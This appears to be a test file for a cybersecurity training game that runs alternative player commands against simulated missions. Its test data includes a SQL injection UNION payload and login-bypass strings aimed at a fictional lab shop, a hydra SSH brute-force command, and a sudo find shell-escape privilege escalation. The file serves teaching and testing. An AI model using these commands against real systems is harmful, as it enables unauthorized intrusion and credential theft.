/* the same steps, solved in other ways a player may know: every one of them has to tick */
import initSqlJs from '../node_modules/sql.js/dist/sql-wasm.js';
import fs from 'node:fs';
import { setSQL } from '../src/engine/web.js';
setSQL(
  await initSqlJs({
    wasmBinary: fs.readFileSync(new URL('../node_modules/sql.js/dist/sql-wasm.wasm', import.meta.url)),
  }),
);
const { byId } = await import('../src/missions/missions.js');
const { newWorld } = await import('../src/engine/kit.js');
const { Shell } = await import('../src/engine/shell.js');
const { Progress } = await import('../src/missions/state.js');
const UNION = "x' UNION ALL SELECT name,password,role FROM users -- -",
  web = ['ssh ops@web01'];
/* mission, step (from 1), commands */
const T = [
  ['term-1', 1, ['pwd; ls -la']],
  ['term-1', 2, ['less welcome.txt']],
  ['term-1', 2, ['cat ./welcome.txt | more']],
  ['term-1', 3, ['head notes/day1.md']],
  ['term-1', 4, ['cat .secret']],
  ['term-1', 4, ['tail ~/.secret']],
  ['term-2', 1, ['cat access.log | wc -l']],
  ['term-2', 1, ['wc -l < access.log']],
  ['term-2', 1, ['wc -l ./access.log']],
  ['term-2', 2, ["awk '$9 == 403' access.log"]],
  ['term-2', 2, ['cat access.log | grep 403']],
  ['term-2', 3, ["cut -d' ' -f1 access.log | sort | uniq -c | sort -nr"]],
  ['recon-1', 1, ['nmap 10.10.10.0/24 -sn']],
  ['recon-1', 1, ['sudo nmap -sn 10.10.10.0/24']],
  ['recon-1', 1, ['nmap -sn 10.10.10.1-254']],
  ['recon-1', 1, ['nmap -sn 10.10.10.*']],
  ['recon-1', 1, ['nmap -sP 10.10.10.0/24']],
  ['recon-1', 2, ['nmap -A 10.10.10.20']],
  ['recon-1', 2, ['nmap 10.10.10.20 -sV -p-']],
  ['recon-1', 2, ['nmap -sV web01']],
  ['recon-1', 2, ['nmap -sC -sV -T4 10.10.10.20']],
  ['recon-1', 3, ['nmap -p3306 10.10.10.40']],
  ['recon-1', 3, ['nmap 10.10.10.40 -p 3306 -Pn']],
  ['web-sqli', 1, [`curl "http://shop.tayri.lab/products?category='"`]],
  ['web-sqli', 1, [`curl http://shop.tayri.lab/products?category=bags%27`]],
  ['web-sqli', 2, [`curl -v -d "user=admin'--&pass=x" http://shop.tayri.lab/login`]],
  ['web-sqli', 2, [`curl -i -X POST -d "user=admin' -- -" -d "pass=x" http://shop.tayri.lab/login`]],
  ['web-sqli', 2, [`curl -i -d "user=' OR 1=1 -- -&pass=x" http://shop.tayri.lab/login`]],
  ['web-sqli', 3, [`curl -s "http://shop.tayri.lab/products?category=${UNION}"`]],
  ['web-sqli', 3, [`curl -s "http://shop.tayri.lab/products?category=${encodeURIComponent(UNION)}"`]],
  ['web-sqli', 3, [`curl -s -G --data-urlencode "category=${UNION}" http://shop.tayri.lab/products`]],
  ['web-sqli', 3, [`curl -s "http://shop.tayri.lab/products?category=${UNION.replace(/ /g, '+')}"`]],
  ['creds-1', 1, ['nmap shop.tayri.lab']],
  ['creds-1', 1, ['nc -zv shop.tayri.lab 22']],
  ['creds-1', 2, ['hydra ssh://shop.tayri.lab -l deploy -P /usr/share/wordlists/common.txt']],
  ['creds-1', 2, ['hydra -l deploy -P /usr/share/wordlists/common.txt shop.tayri.lab ssh']],
  ['creds-1', 2, ['hydra -t 4 -f -l deploy -P /usr/share/wordlists/common.txt ssh://10.10.10.20']],
  ['privesc-1', 2, ['sudo find /etc/passwd -exec /bin/sh \\;']],
  ['privesc-1', 2, ['sudo find . -exec /bin/bash \\; -quit']],
  ['privesc-1', 2, ["sudo /usr/bin/find . -maxdepth 0 -exec /bin/bash ';'"]],
  ['def-harden', 1, ['ssh ops@web01 "sudo cat /etc/ssh/sshd_config"']],
  ['def-harden', 1, [...web, 'cd /etc/ssh', 'cat sshd_config']],
  ['def-harden', 2, [...web, "sudo sed -i 's/PermitRootLogin yes/PermitRootLogin no/g' /etc/ssh/sshd_config"]],
  ...[
    'sudo systemctl restart sshd',
    'sudo systemctl reload ssh',
    'sudo service ssh restart',
    'sudo systemctl restart ssh.service',
  ].map((r) => [
    'def-harden',
    4,
    [
      ...web,
      "sudo sed -i -e 's/PermitRootLogin yes/PermitRootLogin no/' -e 's/PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config",
      r,
    ],
  ]),
  [
    'def-harden',
    5,
    [...web, 'sudo ufw default deny', 'sudo ufw allow 22/tcp', 'sudo ufw allow 443/tcp', 'sudo ufw --force enable'],
  ],
  [
    'def-harden',
    5,
    [...web, 'sudo ufw allow ssh', 'sudo ufw allow https', 'sudo ufw default deny incoming', 'sudo ufw enable'],
  ],
  [
    'def-harden',
    5,
    [...web, 'sudo ufw default deny incoming && sudo ufw allow OpenSSH && sudo ufw allow 443 && sudo ufw enable'],
  ],
  ['def-harden', 5, [...web, 'sudo ufw default deny incoming', 'sudo ufw allow 22,443/tcp', 'sudo ufw enable']],
  ['def-hunt', 4, [...web, 'sudo ufw deny from 203.0.113.66 to any']],
  ['def-hunt', 4, [...web, 'sudo ufw insert 1 deny from 203.0.113.66']],
  ['def-hunt', 4, [...web, 'sudo ufw reject from 203.0.113.66']],
  ['def-webfix', 2, ['ssh ops@shop.tayri.lab', 'cd /etc/shop', 'sudo less shop.conf']],
  [
    'def-webfix',
    4,
    [
      'ssh ops@shop.tayri.lab',
      "sudo sed -i 's/unsafe_sql = yes/unsafe_sql = no/' /etc/shop/shop.conf",
      'sudo systemctl reload nginx',
    ],
  ],
  ['for-image', 2, ['sudo blockdev --setro /dev/sdb1']],
  ['for-image', 3, ['sudo cat /dev/sdb > copy.img']],
  ['for-image', 3, ['sudo cp /dev/sdb usb.img']],
  ['for-image', 3, ['sudo dd if=/dev/sdb bs=4k status=none | tee x.dd | wc -c']],
  ['for-image', 3, ['cd /tmp', 'sudo dd if=/dev/sdb of=/home/analyst/s.raw']],
  ['for-image', 4, ['sudo dd if=/dev/sdb of=s.dd', 'sudo sha256sum /dev/sdb s.dd']],
  [
    'for-image',
    4,
    [
      'sudo dd if=/dev/sdb of=s.dd',
      'grep sha256 case/label.txt | sed "s/sha256 *//;s/$/  s.dd/" > sums',
      'cat s.dd | sha256sum',
    ],
  ],
  ['for-image', 6, ['sudo dd if=/dev/sdb of=s.dd', 'mkdir usb', 'sudo mount -r -o loop,offset=1048576 s.dd usb']],
  ['for-image', 6, ['sudo dd if=/dev/sdb of=part.dd skip=2048', 'sudo mount -o loop,ro part.dd /mnt']],
  ['for-deleted', 2, ['dd if=case/laptop.dd of=part.img bs=512 skip=2048', 'icat part.img 15 | tee out.csv']],
  ['for-deleted', 5, ['foremost -o all case/laptop.dd']],
  ['for-deleted', 5, ['blkls -o 2048 case/laptop.dd > free.bin', 'foremost -i free.bin -o found']],
  ['for-photo', 2, ['mkdir a', "sh -c 'true'; find case/shared -name '*.jpg' -exec unzip -d a {} \\;"]],
  [
    'ph-link',
    3,
    ["curl -s -H 'User-Agent: Firefox/140.0' $(curl -s -I http://go.linkhop.example/r | grep -o 'https:.*')"],
  ],
  ['ph-link', 3, ['curl -L -A "Mozilla/5.0 (X11)" http://go.linkhop.example/r']],
  [
    'ph-auth',
    5,
    [
      'ssh ops@ns1',
      "sudo sed -i 's/+all/a:mx1.tayri.lab include:_spf.postfleet.example -all/' /etc/bind/db.tayri.lab",
      'sudo systemctl restart named',
    ],
  ],
  [
    'ph-auth',
    6,
    [
      'ssh ops@ns1',
      "sudo sed -i 's/p=none/p=quarantine/' /etc/bind/db.tayri.lab",
      'sudo systemctl reload named.service',
    ],
  ],
  ['for-timeline', 1, ['fls -o 2048 -r -m / case/web01.dd | mactime > t.txt']],
];
let bad = 0;
for (const [id, step, cmds] of T) {
  const m = byId(id),
    w = newWorld({ speed: 0.001 }),
    { entry: e } = m.build(w);
  w._mission = m;
  const p = new Progress(w);
  p._mission = m;
  const sh = new Shell(w, w.hosts[e.host], e.user, {});
  let out = '';
  const io = { out: (s) => (out += s), prompt: async () => 'TayriOps-2026', clear() {}, edit() {} };
  if (id === 'privesc-1') {
    const h = w.hosts.web01;
    sh.push(h, 'deploy', {});
  }
  for (const c of cmds) await sh.exec(c, io);
  await new Promise((r) => setTimeout(r, 5));
  let ok = false;
  try {
    ok = !!m.steps[step - 1].check(p);
  } catch (x) {
    out += x.stack;
  }
  w.dispose();
  if (!ok) {
    bad++;
    console.log(
      `FAILED ${id} step ${step}: ${cmds.at(-1)}\n       ${out
        .replace(/\x1b\[\d+m/g, '')
        .trim()
        .slice(-260)
        .replace(/\n/g, '\n       ')}`,
    );
  }
}
console.log(`${T.length - bad} of ${T.length} other ways to solve a step are accepted`);
process.exit(bad ? 1 : 0);
